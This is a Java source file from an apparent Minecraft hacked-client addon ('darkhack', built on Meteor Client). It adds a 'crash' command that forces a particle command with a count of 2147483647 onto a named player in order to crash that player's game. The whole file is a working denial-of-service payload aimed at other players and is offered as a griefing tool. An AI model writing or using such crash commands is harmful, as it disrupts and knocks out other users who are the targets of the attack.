package org.darkreaper.darkhack.commands;

import com.mojang.brigadier.builder.LiteralArgumentBuilder;
import meteordevelopment.meteorclient.commands.Command;
import meteordevelopment.meteorclient.commands.arguments.PlayerListEntryArgumentType;
import meteordevelopment.meteorclient.utils.player.ChatUtils;
import net.minecraft.client.network.PlayerListEntry;
import net.minecraft.command.CommandSource;

import static com.mojang.brigadier.Command.SINGLE_SUCCESS;

public class CrashCommand extends Command {

    // Constructor

    public CrashCommand() {
        super("crash", "Crashes player's game.", "cr");
    }

    @Override
    public void build(LiteralArgumentBuilder<CommandSource> builder) {
        builder.then(argument("player", PlayerListEntryArgumentType.create()).executes(context -> {

            PlayerListEntry player = context.getArgument("player", PlayerListEntry.class);
            String name = player.getProfile().getName();

            ChatUtils.sendPlayerMsg("/minecraft:execute at " + name + " run particle minecraft:explosion ~ ~ ~ ~ ~ ~ 10000 2147483647 force " + name);

            return SINGLE_SUCCESS;
        }));
    }
}
